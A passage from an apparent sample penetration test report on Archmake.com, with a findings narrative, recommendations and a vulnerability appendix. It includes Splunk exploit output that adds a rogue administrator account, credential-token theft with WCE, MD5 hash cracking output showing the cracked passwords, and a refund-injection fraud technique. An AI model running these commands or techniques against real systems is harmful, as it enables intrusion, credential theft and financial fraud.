  added	
  to	
  the	
  Administrators	
  group.	
  




PTR-­‐20120228	
                          Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
             Page	
  12	
  of	
  32

## Page 15

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

  root@archwww:~/exploit# python splunk_exploit.py -h
  Usage: Run splunk_exploit.py -h to see usage options
  Options:
    --version          show program's version number and exit
    -h, --help         show this help message and exit
    -t TARGETHOST      IP Address or hostname of target splunk server
    -c                 Generate CSRF URL only
    -f                   Target is configured to use a Free licence and does
  not
                       permit remote auth
    -w SPLUNKWEB_PORT The Splunk admin interface port (Default: 8000)
    -d SPLUNKD_PORT    The Splunkd Web API port (Default: 8089)
    -u USERFILE        File containing usernames for use in dictionary attack
    -p PASSFILE        File containing passwords for use in dictionary attack
    -U USERNAME        Admin username (if known)
    -P PASSWORD        Admin pasword (if known)
    -e USERPAIR            Attempt to add admin user via priv up directory
  traversal
                       magic. Accepts username:password
  root@archwww:~/exploit# python splunk_exploit.py -t 10.10.0.3 -f
  [i] Splunkd server found. Version:4.2.2
  [i] OS:Windows 0 6
  [i] Splunk web interface discovered
  [i] CVAL:1480339707
  [i] Configured with free licence. No auth required
  [Payload Options]
  [1]   Pseudo Interactive Shell
  [2]   Perl Reverse Shell
  [3]   Command Exec (Blind)
  Please select option 1-3:3
  blind_shell>net user hacker t00rt00rt00r! /add
  [i] Executing Command:net user hacker t00rt00rt00r! /add
  net user hacker t00rt00rt00r! /add
  blind_shell>net localgroup administrators hacker /add
  [i] Executing Command:net localgroup administrators hacker /add
  net localgroup administrators hacker /add
                                                                                                                                                                                	
  

The	
   success	
   of	
   the	
   attack	
   was	
   tested	
   by	
   attempting	
   to	
   use	
   the	
   newly	
   created	
   account	
   to	
   establish	
   an	
  
interactive	
  session	
  on	
  the	
  targeted	
  system	
  via	
  Windows	
  Remote	
  Desktop.	
  




PTR-­‐20120228	
                             Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                    Page	
  13	
  of	
  32

## Page 16

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  




                                                                                                                                                                                                                                                                                                  	
  

With	
  this	
  connection	
  established,	
  we	
  verified	
  that	
  the	
  created	
  account	
  had	
  local	
  administrative	
  access.	
  
At	
  this	
  point,	
  Offensive	
  Security	
  had	
  a	
  level	
  of	
  access	
  equal	
  to	
  sitting	
  at	
  the	
  physical	
  system	
  console	
  of	
  
the	
  newly	
  compromised	
  host.	
  

For	
  details	
  of	
  the	
  exploited	
  vulnerability,	
  please	
  see	
  Appendix	
  A.	
  

Domain	
  Privilege	
  Escalation	
  	
  
To	
   determine	
   the	
   full	
   potential	
   of	
   this	
   compromise,	
   an	
   attempt	
   was	
   made	
   to	
   escalate	
   privileges	
   from	
  
local	
   administrator	
   to	
   domain	
   administrator.	
   Utilizing	
   the	
   compromised	
   Splunk	
   server,	
   Offensive	
  
Security	
   transferred	
   Windows	
   Credential	
   Editor	
   (WCE)6	
   to	
   the	
   remote	
   system	
   through	
   the	
   use	
   of	
   the	
  


	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
   	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  
6
      	
  http://www.ampliasecurity.com/research/wcefaq.html	
  


PTR-­‐20120228	
                                                                                                    Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                                                               Page	
  14	
  of	
  32

## Page 17

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

compromised	
  webserver.	
  WCE	
  is	
  a	
  tool	
  that	
  allows	
  attackers	
  to	
  make	
  use	
  of	
  Windows	
  credentials	
  from	
  
memory	
  and	
  repurpose	
  them	
  for	
  alternate	
  use.	
  

Upon	
  initial	
  transfer	
  of	
  the	
  WCE	
  toolkit	
  to	
  the	
  system,	
  it	
  was	
  discovered	
  that	
  the	
  Domain	
  Administrator	
  
token	
  was	
  present	
  within	
  memory.	
  




                                                                                                                                                                   	
  

With	
  this	
  credential	
  in	
  memory,	
  it	
  was	
  a	
  simple	
  matter	
  of	
  using	
  this	
  token	
  to	
  execute	
  a	
  new	
  command	
  
shell	
  that	
  would	
  operate	
  with	
  Domain	
  Administrator	
  rights.	
  




PTR-­‐20120228	
                         Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
           Page	
  15	
  of	
  32

## Page 18

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  




                                                                                                                                                                             	
  

This	
   shell	
   was	
   then	
   used	
   to	
   run	
   the	
   Microsoft	
   Management	
   Console	
   (MMC)	
   as	
   the	
   Domain	
  
Administrator.	
   With	
   the	
   MMC	
   loaded,	
   the	
   Active	
   Directory	
   Users	
   and	
   Computers	
   snap-­‐in	
   was	
   loaded,	
  
giving	
   the	
   attacker	
   the	
   ability	
   to	
   edit	
   domain	
   entities.	
   This	
   was	
   utilized	
   to	
   create	
   a	
   new	
   network	
  user,	
  
which	
  was	
  subsequently	
  added	
  to	
  the	
  Domain	
  Administrator's	
  group.	
  




PTR-­‐20120228	
                              Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                      Page	
  16	
  of	
  32

## Page 19

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  




                                                                                                                                                                         	
  

This	
   new	
   user	
   was	
   capable	
   of	
   accessing	
   the	
   entire	
   Archmake	
   Active	
   Directory	
   domain,	
   with	
   full	
   rights	
  
and	
  privileges.	
  At	
  this	
  point,	
  the	
  integrity	
  of	
  the	
  entire	
  Windows	
  network	
  is	
  compromised.	
  In	
  terms	
  of	
  
next	
  steps,	
  a	
  true	
  attacker	
  would	
  have	
  multiple	
  tools	
  at	
  their	
  disposal,	
  including:	
  

      o     Utilization	
  of	
  Group	
  Policy	
  to	
  deploy	
  backdoor	
  software	
  on	
  all	
  systems.	
  
      o     Complete	
  exfiltration	
  of	
  all	
  data	
  stored	
  on	
  any	
  system	
  that	
  uses	
  Windows	
  authentication.	
  
      o     Destruction	
  of	
  any	
  and	
  all	
  network	
  resources.	
  
      o     Targeted	
   attacks	
   against	
   any	
   and	
   all	
   employees	
   of	
   Archmake,	
   through	
   the	
   use	
   of	
   information	
  
            gathering	
  tools	
  such	
  as	
  keystroke	
  loggers	
  to	
  identify	
  personal	
  information.	
  
      o     Leveraging	
  this	
  systemic	
  access	
  to	
  conduct	
  attacks	
  against	
  Archmake	
  suppliers	
  and	
  partners	
  that	
  
            maintain	
  a	
  trust	
  relationship	
  with	
  the	
  company.	
  

It	
  was	
  determined	
  that	
  while	
  these	
  steps	
  would	
  be	
  possible,	
  they	
  would	
  be	
  considered	
  outside	
  the	
  scope	
  
of	
  the	
  current	
  engagement.	
  It	
  was	
  demonstrated	
  that	
  a	
  total	
  compromise	
  of	
  the	
  Archmake	
  domain	
  had	
  
been	
  accomplished	
  with	
  a	
  complete	
  loss	
  of	
  integrity	
  for	
  all	
  local	
  systems.	
  

For	
  details	
  of	
  the	
  exploited	
  vulnerability,	
  please	
  see	
  Appendix	
  A.	
  




PTR-­‐20120228	
                           Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
               Page	
  17	
  of	
  32

## Page 20

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

Database	
  Content	
  Exploitation	
  
After	
   the	
   Splunk	
   server	
   was	
   exploited,	
   an	
   examination	
   of	
   its	
   local	
   file	
   systems	
   revealed	
   a	
   directory	
  
containing	
  an	
  executable	
  and	
  a	
  CSV	
  file.	
  




                                                                                                                                                            	
  

Upon	
  investigating	
  the	
  CSV	
  file,	
  it	
  was	
  found	
  to	
  contain	
  Archmake’s	
  customer	
  information	
  that	
  had	
  been	
  
extracted	
  from	
  a	
  database	
  server.	
  




                                                                                                                                                                         	
  




PTR-­‐20120228	
                           Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
               Page	
  18	
  of	
  32

## Page 21

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

It	
   was	
   determined	
   that	
   this	
   file	
   was	
   generated	
   by	
   the	
   exportcsv.exe	
   program.	
   This	
   program	
   was	
  
examined	
   to	
   obtain	
   an	
   understanding	
   of	
   its	
   inner	
   workings,	
   and	
   to	
   determine	
   if	
   it	
   contained	
   any	
  
information	
  that	
  would	
  facilitate	
  access	
  to	
  the	
  database	
  server.	
  

While	
   viewing	
   the	
   program	
   within	
   a	
   debugger,	
   it	
   was	
   discovered	
   that	
   it	
   created	
   a	
   direct	
   connection	
   to	
   a	
  
Microsoft	
  SQL	
  server.	
  The	
  credentials	
  for	
  this	
  connection	
  were	
  hard	
  coded	
  within	
  the	
  application.	
  




                                                                                                                                                                                   	
  

By	
  making	
  use	
  of	
  these	
  credentials,	
  it	
  was	
  possible	
  to	
  make	
  a	
  direct	
  connection	
  to	
  the	
  backend	
  database	
  
server	
  to	
  directly	
  access	
  the	
  data.	
  




                                                                                                                                          	
  

This	
  access	
  allowed	
  us	
  to	
  directly	
  manipulate	
  all	
  data	
  within	
  the	
  database.	
  




PTR-­‐20120228	
                              Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                      Page	
  19	
  of	
  32

## Page 22

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  




                                                                                                                                                 	
  

Utilizing	
   this	
   connection,	
   an	
   export	
   of	
   the	
   database	
   was	
   performed.	
   This	
   resulted	
   in	
   a	
   significant	
  
compromise	
  of	
  customer	
  data.	
  Fields	
  that	
  were	
  extracted	
  included:	
  UserID,	
  First	
  and	
  Last	
  Name,	
  E-­‐mail	
  
address,	
  telephone	
  number,	
  encrypted	
  password,	
  mailing	
  address,	
  and	
  various	
  bits	
  of	
  user	
  information.	
  




                                                                                                                                                                    	
  

After	
  examining	
  the	
  output,	
  it	
  was	
  determined	
  that	
  the	
  password	
  field	
  was	
  composed	
  of	
  MD5	
  hashes.	
  
These	
   hashes	
   were	
   loaded	
   into	
   an	
   Offensive	
   Security	
   operated	
   password	
   cracker.	
   Out	
   of	
   the	
   1000	
  
loaded	
  hashes,	
  996	
  were	
  recovered	
  to	
  clear	
  text	
  in	
  twenty	
  two	
  seconds	
  of	
  operation.	
  




PTR-­‐20120228	
                         Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
            Page	
  20	
  of	
  32

## Page 23

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

  Hashes: 1002
  Unique digests: 1000
  Bitmaps: 13 bits, 8192 entries, 0x00001fff mask, 32768 bytes
  Rules: 1
  GPU-Loops: 128
  GPU-Accel: 40
  Password lengths range: 1 - 15
  Platform: AMD compatible platform found
  Watchdog: Temperature limit set to 90c
  Device #1: Cayman, 2048MB, 0Mhz, 22MCU
  Device #2: Cayman, 2048MB, 0Mhz, 22MCU
  Device #1: Allocating 132MB host-memory
  Device #1: Kernel ./kernels/4098/m0000_a0.Cayman.64.kernel (1132724 bytes)
  Device #2: Allocating 132MB host-memory
  Device #2: Kernel ./kernels/4098/m0000_a0.Cayman.64.kernel (1132724 bytes)

  Scanned dictionary /pentest/passwords/wordlists/hatelist.txt:                                                                      2712389526
  bytes, 232438151 words, 232438151 keyspace, starting attack...

  9d72aa552f6628526ab1e193d4aa0f2b:abode
  7e84b7b8d1c678647abafd23449a1db1:acqua
  79e3d51a81199a960a370f6e4f0ba40c:abnormal
  616efb73c7fc429cd5189f7f95d72746:adige
  8d8bfbd10b5f6d48eb9691bb4871de62:admit
  3b7770f7743e8f01f0fd807f304a21d0:adjust
  c9fe0bd5322a98e0e46ea09d2c319cd2:aflame
  bda059e1d21467e68b86d5b33ff78fc1:absentminded
  e43fd1f89dbc258fe651ac8ecaa7a61a:admonition
  ...
  Status.......: Exhausted
  Input.Mode...: File (/pentest/passwords/wordlists/hatelist.txt)
  Hash.Type....: MD5
  Time.Running.: 22 secs
  Time.Left....: 0 secs
  Time.Util....: 22084.0ms/17923.2ms Real/CPU, 430.8% idle
  Speed........: 10060.4k c/s Real, 67185.3k c/s GPU
  Recovered....: 996/1000 Digests, 0/1 Salts
  Progress.....: 232438151/232438151 (100.00%)
  Rejected.....: 10264581/232438151 (4.42%)
  HW.Monitor.#1: 0% GPU, 51c Temp
  HW.Monitor.#2: 0% GPU, 44c Temp

  Started: Tue Jan 31 13:43:05 2012
  Stopped: Tue Jan 31 13:43:37 2012
                                                                                                                                                             	
  

The	
  effect	
  of	
  this	
  amounts	
  to	
  a	
  serious	
  compromise.	
  The	
  volume	
  of	
  personal	
  information	
  extracted	
  from	
  
the	
  database,	
  combined	
  with	
  the	
  common	
  tendency	
  for	
  password	
  re-­‐use,	
  could	
  significantly	
  impact	
  the	
  
customers	
  of	
  Archmake	
  had	
  this	
  been	
  a	
  real	
  attack.	
  

For	
  details	
  of	
  the	
  exploited	
  vulnerability,	
  please	
  see	
  Appendix	
  A.	
  



PTR-­‐20120228	
                         Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
         Page	
  21	
  of	
  32

## Page 24

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

Attacker	
  Control	
  of	
  Archmake	
  Transactions	
  
While	
  conducting	
  further	
  examination	
  of	
  the	
  database	
  backend,	
  we	
  determined	
  that	
  a	
  number	
  of	
  tables	
  
were	
   being	
   updated	
   on	
   a	
   regular	
   basis.	
   By	
   monitoring	
   the	
   activity	
   of	
   these	
   tables,	
   it	
   was	
   discovered	
   that	
  
as	
   orders	
   were	
   entered	
   into	
   the	
   system,	
   they	
   would	
   be	
   placed	
   into	
   the	
   tables.	
   On	
   a	
   periodic	
   basis,	
  
another	
  process	
  would	
  take	
  action	
  based	
  upon	
  the	
  “Category”.	
  




                                                                                                                                                      	
  

Through	
   a	
   combination	
   of	
   monitoring	
   database	
   activity,	
   and	
   placing	
   orders	
   through	
   the	
   standard	
  
system,	
  it	
  was	
  possible	
  to	
  identify	
  the	
  purpose	
  of	
  a	
  subset	
  of	
  Categories.	
  

                                               1            Standard order, Card charged
                                               2            Unknown
                                               3            Rush order, Card charged
                                               4            Refund, Card refunded funds
                                               5            Unknown
                                               6            Internal order                                                                	
  

Once	
  a	
  mapping	
  of	
  transaction	
  types	
  was	
  created,	
  an	
  attempt	
  was	
  made	
  to	
  manually	
  inject	
  data	
  into	
  this	
  
table.	
  It	
  was	
  discovered	
  that	
  by	
  injecting	
  a	
  valid	
  CustID	
  and	
  an	
  attacker	
  owned	
  credit	
  card	
  number	
  with	
  a	
  
category	
   of	
   4	
   (Refund),	
   an	
   arbitrary	
   amount	
   of	
   money	
   could	
   be	
   refunded	
   to	
   the	
   attackers.	
   This	
   was	
  
verified	
  in	
  cooperation	
  with	
  Archmake	
  under	
  controlled	
  conditions.	
  

It	
  is	
  believed,	
  but	
  not	
  tested,	
  that	
  new	
  orders	
  could	
  be	
  placed	
  and	
  shipped	
  to	
  attacker	
  created	
  customer	
  
entities.	
  This	
  was	
  not	
  verified	
  due	
  to	
  the	
  disruption	
  it	
  would	
  cause	
  to	
  the	
  Archmake	
  workflow.	
  

By	
  exerting	
  control	
  over	
  the	
  backend	
  database	
  system,	
  it	
  was	
  possible	
  to	
  have	
  control	
  over	
  the	
  entirety	
  
of	
   the	
   Archmake	
   order	
   process.	
   This	
   is	
   of	
   extreme	
   importance	
   to	
   Archmake,	
   due	
   to	
   the	
   amount	
   of	
  
disruption	
  it	
  could	
  cause	
  to	
  its	
  business	
  processes.	
  Additionally,	
  the	
  ability	
  of	
  an	
  attacker	
  to	
  obtain	
  direct	
  
financial	
  benefit	
  from	
  this	
  attack	
  makes	
  Archmake	
  an	
  extremely	
  attractive	
  target.	
  

For	
  details	
  of	
  the	
  exploited	
  vulnerability,	
  please	
  see	
  Appendix	
  A.	
                                                                   	
  



PTR-­‐20120228	
                              Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                        Page	
  22	
  of	
  32

## Page 25

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

Conclusion	
  
In	
  the	
  course	
  of	
  the	
  external	
  penetration	
  test,	
  Archmake	
  suffered	
  a	
  cascading	
  series	
  of	
  breaches	
  that	
  led	
  
to	
  conditions	
  that	
  would	
  directly	
  harm	
  the	
  company	
  as	
  well	
  as	
  its	
  customers.	
  

The	
  specific	
  goals	
  of	
  the	
  penetration	
  test	
  were	
  stated	
  as:	
  

      o     Identify	
  if	
  a	
  remote	
  attacker	
  could	
  penetrate	
  Archmake’s	
  defenses.	
  
      o     Determine	
  the	
  impact	
  of	
  a	
  security	
  breach	
  on:	
  
                  o      The	
  integrity	
  of	
  the	
  company’s	
  order	
  systems.	
  
                  o      The	
  confidentiality	
  of	
  the	
  company’s	
  customer	
  information.	
  
                  o      The	
  internal	
  infrastructure	
  and	
  availability	
  of	
  Archmake’s	
  information	
  systems.	
  

These	
  goals	
  of	
  the	
  penetration	
  test	
  were	
  met.	
  It	
  was	
  determined	
  that	
  a	
  remote	
  attacker	
  would	
  be	
  able	
  
to	
   penetrate	
   Archmake’s	
   defenses.	
   To	
   make	
   this	
   situation	
  even	
   worse,	
   the	
   initial	
   attack	
   vector	
   can	
   be	
  
discovered	
  via	
  automated	
  scanning,	
  creating	
  a	
  situation	
  where	
  a	
  remote	
  attack	
  could	
  be	
  initiated	
  on	
  a	
  
non-­‐targeted	
   basis.	
   The	
   impact	
   of	
   this	
   penetration	
   led	
   to	
   the	
   complete	
   control	
   of	
   Archmake's	
  
information	
  systems	
  by	
  the	
  attacker.	
  

Archmake's	
   customer	
   privacy	
   was	
   directly	
   impacted	
   through	
   the	
   attacker's	
   ability	
   to	
   obtain	
   a	
   large	
  
amount	
   of	
   information	
   about	
   them,	
   including	
   clear	
   text	
   passwords,	
   through	
   the	
   use	
   of	
   a	
   brute	
   force	
  
attack.	
  This	
  exposes	
  the	
  customers	
  to	
  direct	
  attack,	
  which	
  could	
  lead	
  to	
  financial	
  impact.	
  Customer	
  trust	
  
in	
  Archmake	
  would	
  be	
  negatively	
  impacted	
  were	
  such	
  an	
  event	
  to	
  occur.	
  

It	
  was	
  possible	
  to	
  obtain	
  complete	
  and	
  total	
  control	
  over	
  the	
  company	
  order	
  process.	
  This	
  provided	
  the	
  
attacker	
  with	
  the	
  ability	
  to	
  steal	
  funds	
  from	
  Archmake,	
  making	
  this	
  attack	
  both	
  very	
  damaging	
  and	
  very	
  
attractive.	
  

Recommendations	
  
Due	
   to	
   the	
   impact	
   to	
   the	
   overall	
   organization	
   as	
   uncovered	
   by	
   this	
   penetration	
   test,	
   appropriate	
  
resources	
  should	
  be	
  allocated	
  to	
  ensure	
  that	
  remediation	
  efforts	
  are	
  accomplished	
  in	
  a	
  timely	
  manner.	
  
While	
   a	
   comprehensive	
   list	
   of	
   items	
   that	
   should	
   be	
   implemented	
   is	
   beyond	
   the	
   scope	
   of	
   this	
  
engagement,	
  some	
  high	
  level	
  items	
  are	
  important	
  to	
  mention.	
  

      1. Implement	
  and	
  enforce	
  implementation	
  of	
  change	
  control	
  across	
  all	
  systems:	
  Misconfiguration	
  
            and	
   insecure	
   deployment	
   issues	
   were	
   discovered	
   across	
   the	
   various	
   systems.	
   The	
   vulnerabilities	
  


PTR-­‐20120228	
                           Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
               Page	
  23	
  of	
  32

## Page 26

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

                         that	
  arose	
  can	
  be	
  mitigated	
  through	
  the	
  use	
  of	
  change	
  control	
  processes	
  on	
  all	
  server	
  systems.	
  
            2. Implement	
  regular	
  firewall	
  rule	
  set	
  reviews:	
  Review	
  the	
  firewall	
  rule	
  set	
  on	
  a	
  regular	
  basis	
  to	
  
                         ensure	
  that	
  all	
  systems	
  open	
  to	
  internal	
  traffic	
  continue	
  to	
  have	
  a	
  business	
  reason	
  to	
  exist.	
  We	
  
                         recommend	
   that	
   NIST	
   SP	
   800-­‐417	
   be	
   consulted	
   for	
   guidelines	
   on	
   firewall	
   configuration	
   and	
  
                         testing.	
  
            3. Implement	
   a	
   patch	
   management	
   program:	
   Operating	
   a	
   consistent	
   patch	
   management	
   program	
  
                         per	
  the	
  guidelines	
  outlined	
  in	
  NIST	
  SP	
  800-­‐408	
  is	
  an	
  important	
  component	
  in	
  maintaining	
  good	
  
                         security	
  posture.	
  This	
  will	
  help	
  to	
  limit	
  the	
  attack	
  surface	
  that	
  results	
  from	
  running	
  unpatched	
  
                         internal	
  services.	
  
            4. Conduct	
   regular	
   vulnerability	
   assessments:	
   As	
   part	
   of	
   an	
   effective	
   organizational	
   risk	
  
                         management	
  strategy,	
  vulnerability	
  assessments	
  should	
  be	
  conducted	
  on	
  a	
  regular	
  basis.	
  Doing	
  
                         so	
   will	
   allow	
   the	
   organization	
   to	
   determine	
   if	
   the	
   installed	
   security	
   controls	
   are	
   installed	
  
                         properly,	
   operating	
   as	
   intended,	
   and	
   producing	
   the	
   desired	
   outcome.	
   Consult	
   NIST	
   SP	
   800-­‐309	
  
                         for	
  guidelines	
  on	
  operating	
  an	
  effective	
  risk	
  management	
  program.	
  
            5. Restrict	
   network	
   access	
   to	
   server	
   management	
   interfaces:	
   Proper	
   network	
   segmentation	
   will	
  
                         reduce	
  exposure	
  to	
  internal	
  attacks	
  against	
  the	
  server	
  environment.	
  Operating	
  a	
  well-­‐designed	
  
                         DMZ	
  will	
  allow	
  Archmake	
  to	
  conduct	
  its	
  e-­‐commerce	
  business	
  in	
  a	
  manner	
  that	
  does	
  not	
  expose	
  
                         internal	
  systems	
  to	
  attack.	
  Consult	
  FIPS	
  19110	
  for	
  guidelines	
  on	
  securing	
  local	
  area	
  networks.	
  
            6. Restrict	
   access	
   to	
   critical	
   systems:	
   It	
   is	
   recommended	
   that	
   the	
   database	
   server	
   be	
   isolated	
   from	
  
                         other	
   systems.	
   If	
   possible,	
   a	
   whitelist	
   of	
   database	
   commands	
   should	
   be	
   implemented	
   specifying	
  
                         the	
  minimum	
  number	
  of	
  commands	
  required	
  to	
  support	
  business	
  operations.	
  This	
  is	
  inline	
  with	
  
                         the	
   system	
   design	
   concept	
   of	
   least	
   privilege,	
   and	
   will	
   limit	
   the	
   amount	
   of	
   damage	
   an	
   attacker	
  
                         can	
  inflict	
  on	
  corporate	
  resources.	
  Consult	
  NIST	
  SP	
  800-­‐27	
  RevA11	
  for	
  guidelines	
  on	
  achieving	
  a	
  
                         security	
  baseline	
  for	
  IT	
  systems.	
  
            7. Apply	
   industry	
   methodologies	
   for	
   secure	
   software	
   design:	
   The	
   use	
   of	
   hard	
   coded	
   credentials	
  
                         within	
   custom	
   applications	
   is	
   highly	
   discouraged.	
   Users	
   should	
   have	
   a	
   need	
   to	
   know,	
   and	
   be	
  

	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
   	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  
7
      	
  http://csrc.nist.gov/publications/nistpubs/800-­‐41-­‐Rev1/sp800-­‐41-­‐rev1.pdf	
  
8
    	
  http://csrc.nist.gov/publications/nistpubs/800-­‐40-­‐Ver2/SP800-­‐40v2.pdf	
  
9
    	
  http://csrc.nist.gov/publications/PubsDrafts.html#SP-­‐800-­‐30-­‐Rev.%201	
  
10
    	
  http://csrc.nist.gov/publications/fips/fips191/fips191.pdf	
  
11
    	
  http://csrc.nist.gov/publications/nistpubs/800-­‐27A/SP800-­‐27-­‐RevA.pdf	
  


PTR-­‐20120228	
                                                                       Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                                                                      Page	
  24	
  of	
  32

## Page 27

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

              required	
   to	
   provide,	
   credentials	
   before	
   accessing	
   confidential	
   and	
   proprietary	
   data.	
   This	
  
              provides	
  better	
  security,	
  and	
  an	
  audit	
  trail	
  that	
  allows	
  the	
  business	
  to	
  tie	
  actions	
  to	
  specific	
  user	
  
              accounts.	
  

For	
  details	
  on	
  the	
  specific	
  exploited	
  vulnerabilities,	
  please	
  see	
  Appendix	
  A.	
  

Risk	
  Rating	
  
The	
  overall	
  risk	
  posed	
  to	
  Archmake	
  as	
  a	
  result	
  of	
  this	
  penetration	
  test	
  is	
  High.	
  A	
  non-­‐targeted	
  attacker	
  
has	
  the	
  potential	
  to	
  damage	
  the	
  company	
  in	
  a	
  manner	
  that	
  would	
  have	
  direct	
  operational	
  and	
  financial	
  
impact.	
  

	
                                                     	
  




PTR-­‐20120228	
                             Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                Page	
  25	
  of	
  32

## Page 28

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

Appendix	
  A:	
  Vulnerability	
  Detail	
  and	
  Mitigation	
  

Risk	
  Rating	
  Scale	
  
In	
   accordance	
   with	
   NIST	
   SP	
   800-­‐30,	
   discovered	
   vulnerabilities	
   are	
   ranked	
   based	
   upon	
   likelihood	
   and	
  
impact	
  to	
  determine	
  overall	
  risk.	
  

Unprotected	
  WP-­‐Admin	
  Access	
  
Rating:	
                         High	
  
Affected	
  System:	
             www.Archmake.com	
  
Description:	
                    Access	
  to	
  the	
  www.Archmake.com	
  administrative	
  interface	
  is	
  only	
  protected	
  by	
  a	
  
                                  username	
  and	
  password	
  combination.	
  It	
  is	
  suggested	
  best	
  practice	
  to	
  only	
  allow	
  
                                  specific	
  hosts	
  access	
  to	
  any	
  administrative	
  interface.	
  
Impact:	
                         If	
   an	
   attacker	
   is	
   able	
   to	
   obtain	
   valid	
   credentials	
   or	
   a	
   valid	
   session	
   to	
   the	
  
                                  administrative	
   interface,	
   there	
   are	
   no	
   additional	
   controls	
   in	
   place	
   to	
   prevent	
  
                                  privilege	
   escalation.	
   In	
   the	
   course	
   of	
   this	
   penetration	
   test,	
   additional	
   layers	
   of	
  
                                  defense	
   at	
   this	
   layer	
   would	
   have	
   mitigated	
   the	
   initially	
   discovered	
   foothold	
  
                                  gained	
  by	
  the	
  attackers.	
  
Remediation:	
                    Implement	
   controls	
   to	
   only	
   allow	
   connections	
   to	
   the	
   administrative	
   interface	
  
                                  from	
  known	
  hosts.	
  A	
  potential	
  method	
  for	
  achieving	
  this	
  could	
  be	
  through	
  only	
  
                                  allowing	
  access	
  from	
  clients	
  that	
  are	
  behind	
  the	
  company	
  VPN	
  or	
  a	
  whitelist	
  of	
  
                                  known	
  trusted	
  hosts.	
  

Vulnerable	
  WordPress	
  Search	
  Plugin	
  
Rating:	
                         High	
  
Affected	
  System:	
             www.Archmake.com	
  
Description:	
                    The	
  www.Archmake.com	
  system	
  is	
  operating	
  with	
  a	
  vulnerable	
  WordPress	
  plugin	
  
                                  (Relevanssi	
   User	
   Searches)	
   that	
   interacts	
   with	
   the	
   public	
   search	
   function	
   of	
   the	
  
                                  site.	
  This	
  vulnerability	
  is	
  exploited	
  by	
  storing	
  javascript,	
  which	
  is	
  then	
  executed	
  as	
  
                                  a	
  stored	
  XSS	
  vulnerability.	
  
Public	
  Exploit:	
              http://www.exploit-­‐db.com/exploits/16233/	
  
Impact:	
                         This	
   vulnerability	
   can	
   be	
   utilized	
   to	
   obtain	
   a	
   valid	
   session	
   to	
   the	
   WordPress	
  
                                  administration	
  interface,	
  providing	
  the	
  attacker	
  with	
  administrative	
  access	
  of	
  the	
  




PTR-­‐20120228	
                         Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                      Page	
  26	
  of	
  32

## Page 29

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

                          overall	
  system.	
  
Remediation:	
            Update	
  the	
  Relevanssi	
  plugin	
  to	
  a	
  version	
  greater	
  than	
  2.7.2.	
  

Webserver	
  Bzip	
  Vulnerability	
  
Rating:	
                 High	
  
Affected	
  System:	
     www.Archmake.com	
  
Description:	
            The	
   version	
   of	
   bzip2	
   running	
   on	
   the	
   remote	
   system	
   is	
   vulnerable	
   to	
   a	
   race	
  
                          condition,	
  that	
  when	
  properly	
  exploited	
  results	
  in	
  arbitrary	
  code	
  execution.	
  
Public	
  Exploit:	
      http://www.exploit-­‐db.com/exploits/18147/	
  
Impact:	
                 By	
  utilizing	
  a	
  public	
  exploit	
  for	
  this	
  flaw,	
  root	
  level	
  privileges	
  can	
  be	
  obtained.	
  
Remediation:	
            Apply	
  vendor-­‐supplied	
  patches	
  to	
  update	
  bzip2	
  to	
  a	
  version	
  greater	
  than	
  1.0.5-­‐6.	
  

Vulnerable	
  Splunk	
  Installation	
  
Rating:	
                 High	
  
Affected	
  System:	
     10.10.0.3	
  
Description:	
            The	
   version	
   of	
   Splunk	
   on	
   the	
   remote	
   host	
   is	
   vulnerable	
   to	
   remote	
